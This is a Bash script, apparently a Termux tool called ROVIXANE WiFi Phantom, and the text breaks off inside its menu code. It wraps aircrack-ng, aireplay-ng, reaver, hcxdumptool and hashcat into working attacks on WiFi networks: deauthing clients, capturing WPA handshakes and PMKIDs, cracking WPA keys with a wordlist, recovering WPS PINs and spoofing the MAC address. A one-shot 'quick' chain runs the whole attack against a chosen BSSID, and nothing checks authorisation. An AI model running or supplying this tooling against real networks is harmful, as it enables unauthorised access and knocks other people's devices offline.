#!/data/data/com.termux/files/usr/bin/bash
# ═══════════════════════════════════════════════════════════════
#  ROVIXANE WiFi PHANTOM  —  v3.0
#  Powerful WiFi Penetration Testing Suite for Termux (Rooted Phone)
#  Author: Imran Rafi (ROVIXANE)  —  2026
# ═══════════════════════════════════════════════════════════════

VERSION="3.0"
AUTHOR="Imran Rafi (ROVIXANE)"
REPO="https://github.com/ROVIXANE/ROVIXANE-WiFi-Phantom"

# ── Color palette ──────────────────────────────────────────────
R=$'\e[0;31m';  G=$'\e[0;32m'; Y=$'\e[1;33m'; B=$'\e[0;34m'
M=$'\e[0;35m';  C=$'\e[0;36m'; W=$'\e[1;37m'; D=$'\e[0;90m'
BG_R=$'\e[41m'; BG_G=$'\e[42m'; BG_M=$'\e[45m'
N=$'\e[0m';     BOLD=$'\e[1m'; ITAL=$'\e[3m'
PHANTOM=${M}${BOLD}; DIM=$'\e[2m'; RESET=$'\e[0m'

# ── Paths ──────────────────────────────────────────────────────
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
DATA_DIR="${SCRIPT_DIR}/data"
REPORTS_DIR="${DATA_DIR}/reports"
CAPTURES_DIR="${DATA_DIR}/captures"
WORDLISTS_DIR="${SCRIPT_DIR}/wordlists"
TOOLS_DIR="${SCRIPT_DIR}/tools"
LOG_FILE="${DATA_DIR}/phantom.log"

# ── WiFi interface (auto-detect) ───────────────────────────────
WIFI_IF="wlan0"
WIFI_MAC=""
MON_IF=""

mkdir -p "$REPORTS_DIR" "$CAPTURES_DIR"

# ── Utility functions ──────────────────────────────────────────
log() {
    local ts
    ts="$(date '+%Y-%m-%d %H:%M:%S')"
    printf "[${ts}] %s\n" "$*" | tee -a "$LOG_FILE"
}

header() {
    printf "\n"
    printf "╔${D}═${N}╗${PHANTOM}  R O V I X A N E   W i F i   P H A N T O M  v%s ${N}│${D}═${N}╗\n" "$VERSION"
    printf "║${D}  ${N}%s${N}${D} ${N} ${PHANTOM}WiFi Pentest Suite${N}  ${D}│${N}${D}  ${N}Termux + Root${D}  ${N}│${D}═${N}║\n" "$AUTHOR"
    printf "╚${D}═${N}╝  ${D}github.com/ROVIXANE/ROVIXANE-WiFi-Phantom${N}"
    printf "\n"
}

sub_header() {
    local title="${1}"
    local len=$(printf "%s" "$title" | wc -c)
    local bar
    bar=$(printf '─%.0s' $(seq 1 $(( ${len} + 6 ))))
    printf "\n${C}${BOLD}  ╔═${N}${C}${bar}${N}\n"
    printf "${C}${BOLD}  ║${N} ${PHANTOM}${BOLD}  ${title}${N}\n"
    printf "${C}${BOLD}  ╚═${N}${C}${bar}${N}${N}\n"
}

info()  { printf "  ${G}▸${N} %s\n" "$1"; }
warn()  { printf "  ${Y}⚠${N} %s\n" "$1"; }
err()   { printf "  ${R}✗${N} ${BOLD}ERROR:${N} %s\n" "$1" >&2; }
ok()    { printf "  ${G}✓${N} %s\n" "$1"; }
dim()   { printf "  ${DIM}  %s${N}\n" "$1"; }
pause() { printf "\n  ${D}[Press ENTER to continue]${N}"; read -r; }

# ── Pre-flight check ───────────────────────────────────────────
check_root() {
    if [ "$(id -u)" -ne 0 ]; then
        printf "  ${R}✗${N} ${BOLD}Root access required.${N}\n"
        printf "    Run this script with:\n"
        printf "      %s\n" "${Y}./wifi-phantom.sh${N}  (with root: use 'su' first, or add:)"
        printf "      %s\n" "${Y}termux-setup-storage${N}"
        printf "    Or: %s\n" "${Y}su && cd %s && ./wifi-phantom.sh${N}" "$SCRIPT_DIR"
        return 1
    fi
}

check_termux() {
    if [ -z "$PREFIX" ] || [ "$PREFIX" != "/data/data/com.termux/files/usr" ]; then
        warn "Running outside Termux? Some tools may not work."
    fi
}

check_tools() {
    local missing=()
    local tools=("wpa_cli" "iw" "wpa_supplicant")
    for t in "${tools[@]}"; do
        if ! command -v "$t" &>/dev/null; then
            missing+=("$t")
        fi
    done
    if [ ${#missing[@]} -gt 0 ]; then
        warn "Missing tools: ${missing[*]}"
        printf "  ${D}Install with: %s${N}\n" "${Y}pkg install ${missing[*]// / }${N}"
    fi
}

# ── WiFi interface detection ───────────────────────────────────
detect_wifi_if() {
    if [ -n "$MON_IF" ] && [ -n "$MON_IF" ]; then
        WIFI_IF="$MON_IF"
        return
    fi
    for ifname in wlan0 wlan1 wlan2 ath0 wlx* ath*; do
        if ip link show "$ifname" &>/dev/null 2>&1; then
            WIFI_IF="$ifname"
            break
        fi
    done
    if [ -z "$WIFI_IF" ] || [ "$WIFI_IF" = "wlan0" ]; then
        # Try to find any WiFi-like interface
        WIFI_IF=$(ip -br link 2>/dev/null | grep -E 'wlan|wlp|ath' | awk '{print $1}' | head -1)
    fi
    if [ -z "$WIFI_IF" ]; then
        WIFI_IF="wlan0"
    fi
    WIFI_MAC=$(ip link show "$WIFI_IF" 2>/dev/null | grep -oP 'link/ether \K[0-9a-f:]{17}' | head -1)
    info "WiFi interface: ${C}${BOLD}${WIFI_IF}${N} (MAC: ${C}${WIFI_MAC:-unknown}${N})"
}

# ── Create monitor mode ────────────────────────────────────────
create_monitor() {
    local mon_if="mon0"
    local rc=1

    if ! command -v iw &>/dev/null; then
        err "iw not found. Install: pkg install wireless-tools"
        return 1
    fi

    # Check if already in monitor mode
    if iw dev 2>/dev/null | grep -q "type monitor"; then
        MON_IF=$(iw dev 2>/dev/null | awk '/type monitor/{print $2}' | head -1)
        if [ -n "$MON_IF" ]; then
            info "Monitor mode already active: ${C}${MON_IF}${N}"
            return 0
        fi
    fi

    # Try creating virtual interface
    if iw dev "$WIFI_IF" interface add "$mon_if" type monitor 2>/dev/null; then
        info "Monitor interface created: ${C}${mon_if}${N}"
    else
        warn "Could not create monitor interface. Trying to switch existing..."
        # Try to put existing interface in monitor mode
        if ip link set "$WIFI_IF" down 2>/dev/null && \
           iw dev "$WIFI_IF" set type monitor 2>/dev/null; then
            mon_if="$WIFI_IF"
            info "Switched ${C}${WIFI_IF}${N} to monitor mode"
        else
            err "Failed to create/switch to monitor mode."
            err "This chipset may not support monitor mode well."
            err "Try: su; ip link set wlan0 down; iw dev wlan0 set type monitor; ip link set wlan0 up"
            return 1
        fi
    fi

    ip link set "$mon_if" up 2>/dev/null
    sleep 0.5

    if ip link show "$mon_if" &>/dev/null; then
        MON_IF="$mon_if"
        ok "Monitor mode ready: ${C}${BOLD}${MON_IF}${N}"
        return 0
    else
        err "Monitor interface ${mon_if} not found after creation"
        return 1
    fi
}

destroy_monitor() {
    if [ -n "$MON_IF" ] && [ "$MON_IF" != "$WIFI_IF" ]; then
        ip link set "$MON_IF" down 2>/dev/null
        iw dev "$WIFI_IF" del "$MON_IF" 2>/dev/null
        sleep 0.5
        info "Monitor interface ${C}${MON_IF}${N} removed"
    fi
    # Restore managed mode
    if ip link show "$WIFI_IF" &>/dev/null; then
        ip link set "$WIFI_IF" down 2>/dev/null
        iw dev "$WIFI_IF" set type managed 2>/dev/null
        ip link set "$WIFI_IF" up 2>/dev/null
        sleep 0.5
        info "Restored ${C}${WIFI_IF}${N} to managed mode"
    fi
}

# ── Scan: list nearby networks ─────────────────────────────────
do_scan() {
    sub_header "WLAN SCANNER — Nearby Networks"

    if ! create_monitor; then
        printf "  ${D}Falling back to managed-mode scan...${N}\n"
        # Fallback: use wpa_cli scan
        if command -v wpa_cli &>/dev/null; then
            wpa_cli -i "$WIFI_IF" scan 2>/dev/null
            sleep 2
            wpa_cli -i "$WIFI_IF" scan_results 2>/dev/null | tail -n +2 | \
                awk -F'\t' '{printf "  %s  %s  %s  %s\n", $4, $1, $2, $3}'
        else
            err "No scan method available."
            return 1
        fi
    fi

    # Use airodump-ng or iw for scan
    local scan_file="${CAPTURES_DIR}/scan_$(date +%H%M%S).txt"

    if command -v airodump-ng &>/dev/null; then
        timeout 10 airodump-ng --channel 1-14 -a --output-format csv -w "${scan_file}_ai" "$MON_IF" 2>/dev/null &
        local pid=$!
        sleep 10
        kill $pid 2>/dev/null
        sleep 1
    fi

    # Parse and display
    printf "\n"
    printf "  ${DIM}──────────────────────────────────────────────────────────────────────${N}\n"
    printf "  ${C}${BOLD}%-4s  %-25s  %-12s  %-8s  %s${N}\n" "CH" "BSSID" "ESSID" "WPA" "SIGNAL"
    printf "  ${DIM}──────────────────────────────────────────────────────────────────────${N}\n"

    # Try iw scan
    if [ -n "$MON_IF" ] && iw dev "$MON_IF" scan &>/dev/null; then
        iw dev "$MON_IF" scan 2>/dev/null | \
            awk '
            /bss/ { if (bss != "") print ch, bss, ssid, wpa, sig; bss=""; ssid=""; wpa=""; sig="" }
            /SSID/ { match($0, /SSID: (.+)/, a); ssid=a[1] }
            /signal/ { match($0, /signal: (-?[0-9]+)/, a); sig=a[1] }
            /channel/ { match($0, /channel: ([0-9]+)/, a); ch=a[1] }
            /RSN/ { wpa="WPA2" }
            /WPA/ { if (wpa=="") wpa="WPA" }
            /IE: vendor/ { }
            END { if (bss != "") print ch, bss, ssid, wpa, sig }
            ' 2>/dev/null | head -40
    fi

    # If we have an airodump CSV, use it
    local ai_csv="${scan_file}_ai-01.csv"
    if [ -f "$ai_csv" ]; then
        printf "\n  ${DIM}─ From airodump-ng: ──────────────────────────────────────────────${N}\n"
        awk -F',' '
        NR>1 && $1!="" {
            ch=$12; bss=$1; e=$(($3)); wpa="";
            if ($14 ~ /WPA/) wpa="WPA2"
            if ($14 ~ /TKIP/) wpa="WPA"
            printf "  %s  %s  %s  %s  %s\n", ch, bss, substr($1,1,25), wpa, $2
        }' "$ai_csv" 2>/dev/null | head -40
    fi

    printf "  ${DIM}──────────────────────────────────────────────────────────────────────${N}\n"
    printf "  ${D}Scan complete. Select a target BSSID for further testing.${N}\n"
}

# ── WPA/WPA2 Handshake capture ─────────────────────────────────
do_handshake() {
    sub_header "WPA/WPA2 HANDSHAKE CAPTURE"

    local bssid
    if [ -n "$1" ]; then
        bssid="$1"
    else
        printf "  Target BSSID (e.g. AA:BB:CC:DD:EE:FF): "
        read -r bssid
        if [ -z "$bssid" ]; then err "No BSSID provided"; return 1; fi
    fi

    if ! create_monitor; then return 1; fi

    local pcap_file="${CAPTURES_DIR}/wpa_$(date +%Y%m%d_%H%M%S).pcap"
    local bssid_filter="$bssid"

    printf "  ${G}▸${N} Starting capture on ${C}${MON_IF}${N} targeting ${C}${BOLD}${bssid}${N}...\n"
    printf "  ${D}Waiting for a client to deauth... (press Ctrl+C to stop)${N}\n"

    # Use airodump-ng if available, else tcpdump
    if command -v airodump-ng &>/dev/null; then
        airodump-ng --bssid "$bssid" -c 1 -w "${pcap_file%.pcap}" "$MON_IF" &
        local pid=$!
        sleep 2

        # Deauth attack with aireplay
        if command -v aireplay-ng &>/dev/null; then
            local client_mac
            client_mac=$(timeout 5 airodump-ng --bssid "$bssid" "$MON_IF" 2>/dev/null | \
                awk '/Clients/,$0' | grep -oP '[0-9A-F]{2}:([0-9A-F]{2}:){4}[0-9A-F]{2}' | head -1)
            if [ -n "$client_mac" ]; then
                printf "  ${Y}⚡${N} Sending deauth to client ${C}${client_mac}${N}...\n"
                timeout 15 aireplay-ng --deauth 10 -a "$bssid" -c "$client_mac" -i "$MON_IF" 2>/dev/null
            else
                timeout 15 aireplay-ng --deauth 10 -a "$bssid" -i "$MON_IF" 2>/dev/null
            fi
        else
            printf "  ${D}No aireplay-ng found — capturing passively (clients must connect).${N}\n"
        fi

        # Wait up to 30s for capture
        for i in $(seq 1 30); do
            if [ -f "${pcap_file%.pcap}.cap" ] && grep -q "4-Way Handshake" "${pcap_file%.pcap}.cap" 2>/dev/null; then
                printf "\n  ${G}✓${N} ${BOLD}4-Way Handshake captured!${N}\n"
                break
            fi
            sleep 1
        done

        kill $pid 2>/dev/null
        wait $pid 2>/dev/null

        if [ -f "${pcap_file%.pcap}.cap" ]; then
            mv "${pcap_file%.pcap}.cap" "${pcap_file}" 2>/dev/null
            printf "  ${G}✓${N} Captured: ${C}${pcap_file}${N}\n"
        fi
    else
        # Fallback: tcpdump
        timeout 30 tcpdump -i "$MON_IF" -w "$pcap_file" "$bssid_filter" 2>/dev/null
        printf "  ${G}✓${N} Captured: ${C}${pcap_file}${N}\n"
    fi

    destroy_monitor

    # Offer to crack
    printf "\n  Crack this handshake? (y/n): "
    read -r ans
    if [[ "$ans" =~ ^[Yy]$ ]]; then
        do_crack "$pcap_file"
    fi
}

# ── WPA/WPA2 password crack ────────────────────────────────────
do_crack() {
    sub_header "WPA/WPA2 PASSWORD CRACKER"

    local pcap="${1:-${CAPTURES_DIR}/wpa_$(date +%Y%m%d).pcap}"
    if [ ! -f "$pcap" ]; then
        printf "  ${D}Select a captured pcap file:${N}\n"
        ls -1t "$CAPTURES_DIR"/*.pcap 2>/dev/null | head -10
        printf "  File: "
        read -r pcap
        pcap="${CAPTURES_DIR}/$pcap"
    fi

    if [ ! -f "$pcap" ]; then
        err "Pcap file not found: $pcap"
        return 1
    fi

    # Select wordlist
    local wordlist="${WORDLISTS_DIR}/rockyou-10000.txt"
    if [ ! -f "$wordlist" ]; then
        printf "  Wordlist: (default: %s)\n" "$wordlist"
        printf "  Custom wordlist path: "
        read -r custom_wl
        if [ -n "$custom_wl" ]; then
            wordlist="$custom_wl"
        fi
    fi

    if [ ! -f "$wordlist" ]; then
        err "Wordlist not found: $wordlist"
        return 1
    fi

    printf "  ${G}▸${N} Pcap: ${C}${pcap}${N}\n"
    printf "  ${G}▸${N} Wordlist: ${C}${wordlist}${N} ($(wc -l < "$wordlist") words)\n"

    local out_file="${REPORTS_DIR}/crack_$(date +%H%M%S).out"

    if command -v aircrack-ng &>/dev/null; then
        printf "  ${D}Starting aircrack-ng (this can take a while)...${N}\n"
        aircrack-ng "$pcap" -w "$wordlist" -o "$out_file" 2>&1 | tee -a "$LOG_FILE"

        if [ -f "$out_file" ] && grep -q "found key" "$out_file" 2>/dev/null; then
            local key
            key=$(grep -oP 'Key: \K.*' "$out_file" | head -1)
            printf "\n  ${BG_G} ${R}${BOLD}  WPA KEY FOUND: %s${N}\n" "$key"
            printf "  ${G}✓${N} Full result: ${C}${out_file}${N}\n"
            return 0
        fi
    elif command -v hashcat &>/dev/null; then
        # Convert pcap to hcxpcapng then use hashcat
        if command -v hcxpcapngtool &>/dev/null; then
            local hcx_file="${CAPTURES_DIR}/wpa_$(date +%H%M%S).hcx"
            hcxpcapngtool -o "$hcx_file" "$pcap" 2>/dev/null

            printf "  ${D}Starting hashcat (mode 22000)...${N}\n"
            hashcat -m 22000 "$hcx_file" "$wordlist" -o "${REPORTS_DIR}/hashcat_out.txt" 2>&1 | tee -a "$LOG_FILE"
        fi
    elif command -v eapol2hcx &>/dev/null; then
        local hcx_file="${CAPTURES_DIR}/wpa_$(date +%H%M%S).hcx"
        eapol2hcx "$pcap" "$hcx_file" 2>/dev/null
        hashcat -m 22000 "$hcx_file" "$wordlist" 2>&1 | tee -a "$LOG_FILE"
    else
        err "No cracking tool found. Install aircrack-ng or hashcat."
        return 1
    fi

    if [ -f "$out_file" ] && [ -s "$out_file" ]; then
        printf "\n  ${G}✓${N} Results: ${C}${out_file}${N}\n"
    else
        printf "\n  ${Y}⚠${N} No key found with this wordlist. Try a larger wordlist or PMKID attack.\n"
    fi
}

# ── WPS scan ───────────────────────────────────────────────────
do_wps_scan() {
    sub_header "WPS SCAN — Find WPS-enabled Networks"

    if ! create_monitor; then return 1; fi

    printf "  ${D}Scanning for WPS-enabled APs (10s)...${N}\n"
    timeout 10 airodump-ng -t "$MON_IF" 2>/dev/null | grep -E "WPS" | head -20

    printf "\n  ${G}▸${N} If you see WPS:1, try Reaver to recover PIN:\n"
    printf "    %s\n" "${Y}reaver -i $MON_IF -b <BSSID> -vv${N}"
    destroy_monitor
}

# ── Reaver WPS attack ──────────────────────────────────────────
do_reaver() {
    sub_header "REAVER — WPS PIN RECOVERY"

    local bssid
    if [ -n "$1" ]; then bssid="$1"; else
        printf "  Target BSSID: "; read -r bssid
    fi

    if ! create_monitor; then return 1; fi
    if ! command -v reaver &>/dev/null; then
        err "reaver not found. Install: pkg install reaver"
        destroy_monitor
        return 1
    fi

    printf "  ${D}Starting reaver on ${C}${bssid}${N} (this may take 5-30 min)...${N}\n"
    reaver -i "$MON_IF" -b "$bssid" -vv -K 1 -c 1 2>&1 | tee -a "$LOG_FILE"

    destroy_monitor
}

# ── Deauth / disconnect attack ─────────────────────────────────
do_deauth() {
    sub_header "DEAUTH ATTACK — Disconnect a Client"

    local bssid client
    bssid="${1:-}"
    if [ -z "$bssid" ]; then
        printf "  AP BSSID: "; read -r bssid
    fi
    if [ -z "$bssid" ]; then err "No BSSID"; return 1; fi

    if ! create_monitor; then return 1; fi
    if ! command -v aireplay-ng &>/dev/null; then
        err "aireplay-ng not found. Install: pkg install aircrack-ng"
        destroy_monitor
        return 1
    fi

    printf "  ${D}Looking for connected clients...${N}\n"
    local clients
    clients=$(timeout 5 airodump-ng --bssid "$bssid" "$MON_IF" 2>/dev/null | \
        awk '/Clients/,$0' | grep -oP '[0-9A-F]{2}:([0-9A-F]{2}:){4}[0-9A-F]{2}' | sort -u)

    if [ -z "$clients" ]; then
        warn "No clients found on $bssid. Sending to broadcast."
        timeout 10 aireplay-ng --deauth 15 -a "$bssid" -i "$MON_IF" 2>&1
    else
        printf "  ${G}▸${N} Clients found:\n"
        local i=1
        local client_list=""
        while IFS= read -r mac; do
            printf "    ${C}%d.${N} ${mac}\n" "$i"
            client_list="$client_list $mac"
            i=$((i+1))
        done <<< "$clients"
        printf "  Select client number (0=broadcast): "; read -r choice
        local target
        if [ "$choice" = "0" ]; then
            target=""
        else
            target=$(echo $client_list | awk -v n="$choice" '{print $n}')
        fi

        if [ -n "$target" ]; then
            printf "  ${D}Sending deauth to ${C}${target}${N}...\n"
            timeout 10 aireplay-ng --deauth 20 -a "$bssid" -c "$target" -i "$MON_IF" 2>&1
        else
            timeout 10 aireplay-ng --deauth 20 -a "$bssid" -i "$MON_IF" 2>&1
        fi
    fi

    destroy_monitor
}

# ── PMKID capture ──────────────────────────────────────────────
do_pmkid() {
    sub_header "PMKID CAPTURE — No Client Needed"

    if ! create_monitor; then return 1; fi

    if ! command -v hcxdumptool &>/dev/null; then
        err "hcxdumptool not found. Install: pkg install hcxdumptool"
        destroy_monitor
        return 1
    fi

    local target
    printf "  AP BSSID (blank=all): "; read -r target

    if [ -n "$target" ]; then
        timeout 60 hcxdumptool -i "$MON_IF" -o "${CAPTURES_DIR}/pmkid_$(date +%H%M%S).hcx" \
            --active --filterlist=whitelist.oui -a "$target" 2>&1 | tee -a "$LOG_FILE"
    else
        timeout 60 hcxdumptool -i "$MON_IF" -o "${CAPTURES_DIR}/pmkid_$(date +%H%M%S).hcx" \
            --active 2>&1 | tee -a "$LOG_FILE"
    fi

    destroy_monitor

    printf "  ${D}Check captured PMKIDs with: %s${N}\n" "${Y}hcxpcapngtool -C ${CAPTURES_DIR}/pmkid_*.hcx${N}"
}

# ── Channel survey ─────────────────────────────────────────────
do_survey() {
    sub_header "CHANNEL SURVEY — Band Utilization"

    if ! create_monitor; then return 1; fi

    for ch in 1 6 11; do
        printf "  ${G}▸${N} Channel ${C}${BOLD}${ch}${N}:"
        timeout 5 airodump-ng -c $ch "$MON_IF" 2>/dev/null | \
            grep -c "^[0-9A-F]" | xargs -I{} printf " {} networks\n"
    done

    destroy_monitor
}

# ── MAC spoof ──────────────────────────────────────────────────
do_mac_spoof() {
    sub_header "MAC SPOOFING"

    local new_mac
    if [ -n "$1" ]; then
        new_mac="$1"
    else
        printf "  New MAC (e.g. AA:BB:CC:DD:EE:FF): "; read -r new_mac
    fi

    if [ -z "$new_mac" ]; then err "No MAC provided"; return 1; fi

    # Generate random MAC if not specified
    if [ -z "$new_mac" ]; then
        new_mac=$(printf "02:%02x:%02x:%02x:%02x:%02x" \
            $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) \
            $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)))
    fi

    printf "  ${D}Current MAC: ${C}${WIFI_MAC}${N}\n"
    printf "  ${D}New MAC:     ${C}${new_mac}${N}\n"

    ip link set "$WIFI_IF" down 2>/dev/null
    ip link set "$WIFI_IF" address "$new_mac" 2>/dev/null
    ip link set "$WIFI_IF" up 2>/dev/null

    sleep 1
    local new_actual
    new_actual=$(ip link show "$WIFI_IF" 2>/dev/null | grep -oP 'link/ether \K[0-9a-f:]{17}')
    printf "  ${G}✓${N} MAC is now: ${C}${BOLD}${new_actual}${N}\n"
    printf "  ${D}To restore: ip link set $WIFI_IF down; ip link set $WIFI_IF address $WIFI_MAC; ip link set $WIFI_IF up${N}\n"
}

# ── Hidden network connect ─────────────────────────────────────
do_connect_hidden() {
    sub_header "CONNECT TO HIDDEN NETWORK"

    local ssid bssid pass key_mgmt
    printf "  SSID: "; read -r ssid
    printf "  BSSID: "; read -r bssid
    printf "  Password: "; read -r pass
    printf "  Key Mgmt (WPA-PSK/WPA2-PSK/WPA3-SAE, default WPA2-PSK): "; read -r key_mgmt
    key_mgmt="${key_mgmt:-WPA2-PSK}"

    local conf="/data/data/com.termux/files/usr/etc/wpa_supplicant.conf"
    printf "\n" > "$conf"
    cat >> "$conf" <<EOF
network={
    ssid="${ssid}"
    bssid=${bssid}
    scan_ssid=1
    key_mgmt=${key_mgmt}
    psk="${pass}"
}
EOF

    printf "  ${D}Writing wpa_supplicant.conf and connecting...${N}\n"
    if command -v wpa_supplicant &>/dev/null; then
        wpa_supplicant -i "$WIFI_IF" -c "$conf" &
        sleep 3
        if wpa_cli -i "$WIFI_IF" status 2>/dev/null | grep -q "wpa_state=COMPLETED"; then
            ok "Connected to hidden network ${C}${ssid}${N}!"
        else
            wpa_cli -i "$WIFI_IF" status 2>/dev/null
            warn "Connection state — check output above"
        fi
    fi
}

# ── Connect to any network ─────────────────────────────────────
do_connect() {
    sub_header "CONNECT TO NETWORK"

    local ssid pass key_mgmt
    printf "  SSID: "; read -r ssid
    printf "  Password: "; read -r pass
    printf "  Key Mgmt (WPA-PSK/WPA2-PSK/WPA3-SAE, default WPA2-PSK): "; read -r key_mgmt
    key_mgmt="${key_mgmt:-WPA2-PSK}"

    local conf="/data/data/com.termux/files/usr/etc/wpa_supplicant.conf"
    printf "\n" > "$conf"
    cat >> "$conf" <<EOF
network={
    ssid="${ssid}"
    key_mgmt=${key_mgmt}
    psk="${pass}"
}
EOF

    printf "  ${D}Connecting to ${C}${ssid}${N}...\n"
    if command -v wpa_supplicant &>/dev/null; then
        wpa_supplicant -i "$WIFI_IF" -c "$conf" &
        sleep 3
        if wpa_cli -i "$WIFI_IF" status 2>/dev/null | grep -q "wpa_state=COMPLETED"; then
            ok "Connected to ${C}${ssid}${N}!"
        else
            wpa_cli -i "$WIFI_IF" status 2>/dev/null
        fi
    fi
}

# ── Disconnect from network ────────────────────────────────────
do_disconnect() {
    sub_header "DISCONNECT FROM NETWORK"
    pkill wpa_supplicant 2>/dev/null
    ok "Disconnected from current WiFi network"
}

# ── Network info ───────────────────────────────────────────────
do_info() {
    sub_header "CURRENT NETWORK INFO"

    if command -v wpa_cli &>/dev/null; then
        printf "  ${C}wpa_cli status:${N}\n"
        wpa_cli -i "$WIFI_IF" status 2>/dev/null | sed 's/^/    /'
        printf "\n  ${C}IP address:${N}\n"
        ip addr show "$WIFI_IF" 2>/dev/null | grep -E "inet |link" | sed 's/^/    /'
    fi
}

# ── Report ─────────────────────────────────────────────────────
do_report() {
    sub_header "REPORTS"
    if ls -1t "$REPORTS_DIR"/* 2>/dev/null | head -10 | grep -q .; then
        printf "  ${C}Recent reports:${N}\n"
        ls -lt "$REPORTS_DIR" | head -10 | sed 's/^/  /'
    else
        dim "No reports yet."
    fi
}

# ── Main menu ──────────────────────────────────────────────────
show_menu() {
    printf "\n"
    printf "  ${PHANTOM}╔══════════════════════════════════════════════════╗${N}\n"
    printf "  ${PHANTOM}║${N}          ${C}${BOLD}   W I F I   P E N T E S T   S U I T E   ${N}${PHANTOM}║${N}\n"
    printf "  ${PHANTOM}╚══════════════════════════════════════════════════╝${N}\n"
    printf "\n"
    printf "  ${G} 1.${N} ${BOLD}Scan Networks${N}                    ${G} 8.${N} ${BOLD}Deauth Attack${N}\n"
    printf "  ${G} 2.${N} ${BOLD}Capture WPA Handshake${N}           ${G} 9.${N} ${BOLD}PMKID Capture${N}\n"
    printf "  ${G} 3.${N} ${BOLD}Crack WPA/WPA2 Password${N}         ${G}10.${N} ${BOLD}MAC Spoofing${N}\n"
    printf "  ${G} 4.${N} ${BOLD}WPS Scan${N}                        ${G}11.${N} ${BOLD}Connect Hidden Network${N}\n"
    printf "  ${G} 5.${N} ${BOLD}Reaver (WPS PIN)${N}                ${G}12.${N} ${BOLD}Connect to Network${N}\n"
    printf "  ${G} 6.${N} ${BOLD}Channel Survey${N}                  ${G}13.${N} ${BOLD}Disconnect${N}\n"
    printf "  ${G} 7.${N} ${BOLD}Network Info${N}                    ${G}14.${N} ${BOLD}Reports${N}\n"
    printf "                                   ${G}15.${N} ${BOLD}Exit${N}\n"
    printf "  ${D}──────────────────────────────────────────────────────────${N}\n"
    printf "  ${M} ${BOLD}Select option:${N} "
}

# ── Quick one-shot ─────────────────────────────────────────────
run_quick() {
    local target_bssid="$1"
    sub_header "QUICK PENTEST — Full Attack Chain on $target_bssid"

    # 1. Scan
    printf "\n  ${G}[1/5]${N} Scanning target AP...\n"
    if [ -n "$MON_IF" ] || create_monitor; then
        timeout 5 airodump-ng --bssid "$target_bssid" -c 1 "$MON_IF" 2>/dev/null
    fi

    # 2. Deauth
    printf "\n  ${G}[2/5]${N} Deauthing clients to force reconnection...\n"
    if command -v aireplay-ng &>/dev/null; then
        timeout 10 aireplay-ng --deauth 10 -a "$target_bssid" -i "$MON_IF" 2>&1 | tail -3
    fi

    # 3. Capture handshake
    printf "\n  ${G}[3/5]${N} Capturing WPA handshake...\n"
    local pcap="${CAPTURES_DIR}/quick_$(date +%H%M%S).pcap"
    if command -v airodump-ng &>/dev/null; then
        airodump-ng --bssid "$target_bssid" -c 1 -w "${pcap%.pcap}" "$MON_IF" &
        local pid=$!
        sleep 15
        kill $pid 2>/dev/null
        wait $pid 2>/dev/null
    fi

    # 4. Crack
    printf "\n  ${G}[4/5]${N} Attempting to crack password...\n"
    do_crack "$pcap"

    # 5. Connect
    printf "\n  ${G}[5/5]${N} Test connectivity...\n"
    do_info
}

# ── Banner ─────────────────────────────────────────────────────
show_banner() {
    clear 2>/dev/null
    printf "\n"
    printf "${PHANTOM}                    ▄██████    ▄████████  ▄██   ▄${N}\n"
    printf "${PHANTOM}                   ███    ███ ███    ███ ███   ██                ${W}${BOLD}ROVIXANE${N}\n"
    printf "${PHANTOM}                   ███    █░  ███    █░  ▀██ ████                ${PHANTOM}WiFi Phantom${N}\n"
    printf "${PHANTOM}                   ███    ░▀  ███    █▄  ▀████████%44s\n" ""
    printf "${PHANTOM}                   ░██        ███    ███  ▀ ▄███▀                ${W}v${VERSION}${N}\n"
    printf "${PHANTOM}                   ░██   █▄  ███    ███   ███                    ${D}Termux + Root${N}\n"
    printf "${PHANTOM}                   ░██████▄  ██████████   ▀███                   ${C}WiFi Pentest Suite${N}\n"
    printf "${PHANTOM}                    ▀ZY████▄ ███    ▀    ▀ █ █ █                 ${D}Author: ${AUTHOR}${N}\n"
    printf "${PHANTOM}                      ██████  ███            █ █ █                ${D}${REPO}${N}\n"
    printf "${PHANTOM}                     ███    ▄ ███            █   █\n"
    printf "${PHANTOM}                    ████████  ███           █     █${N}\n"
    printf "${PHANTOM}                    ███    █  ███          ███   ███${N}\n"
    printf "${PHANTOM}                    █████████  █████████  █████████${N}\n"
}

# ── Main ───────────────────────────────────────────────────────
main() {
    local cmd="${1:-}"

    show_banner
    printf "\n"

    detect_wifi_if

    case "$cmd" in
        scan)        do_scan ;;
        handshake)   do_handshake "${2:-}" ;;
        crack)       do_crack "${2:-}" ;;
        wps)         do_wps_scan ;;
        reaver)      do_reaver "${2:-}" ;;
        deauth)      do_deauth "${2:-}" ;;
        pmkid)       do_pmkid ;;
        survey)      do_survey ;;
        mac)         do_mac_spoof "${2:-}" ;;
        hidden)      do_connect_hidden ;;
        connect)     do_connect ;;
        disconnect)  do_disconnect ;;
        info)        do_info ;;
        report)      do_report ;;
        quick)       run_quick "${2:-}" ;;
        help|--help|-h)
            cat <<'EOF'

  USAGE
    ./wifi-phantom.sh <command> [args]

  COMMANDS
    scan              Scan nearby WiFi networks
    handshake <BSSID> Capture WPA/WPA2 4-way handshake
    crack <PCAP>      Crack WPA/WPA2 password with wordlist
    wps               Scan for WPS-enabled networks
    reaver <BSSID>    Recover WPS PIN via Reaver
    deauth <BSSID>    Send deauth frames to disconnect clients
    pmkid             Capture PMKIDs (no client needed)
    survey            Channel utilization survey (ch 1/6/11)
    mac <MAC>         Spoof WiFi MAC address
    hidden            Connect to hidden SSID
    connect           Connect to WiFi network
    disconnect        Disconnect from WiFi
    info              Show current network info
    report            List generated reports
    quick <BSSID>     Full attack chain (scan→deauth→capture→crack)
    help              Show this help

  EXAMPLES
    ./wifi-phantom.sh scan
    ./wifi-phantom.sh handshake AA:BB:CC:DD:EE:FF
    ./wifi-phantom.sh quick AA:BB:CC:DD:EE:FF
    ./wifi-phantom.sh deauth AA:BB:CC:DD:EE:FF

EOF
            ;;
        *)
            if [ -z "$cmd" ]; then
                show_menu
                read -r choice
                case "$choice" in
                    1)  do_scan ;;
                    2)  do_handshake ;;
                    3)  do_crack ;;
                    4)  do_wps_scan ;;
                    5)  do_reaver ;;
                    6)  do_survey ;;
                    7)  do_info ;;
                    8)  do_deauth ;;
                    9)  do_pmkid ;;
                    10) do_mac_spoof ;;
                    11) do_connect_hidden ;;
                    12) do_connect ;;
                    13) do_disconnect ;;
                    14) do_report ;;
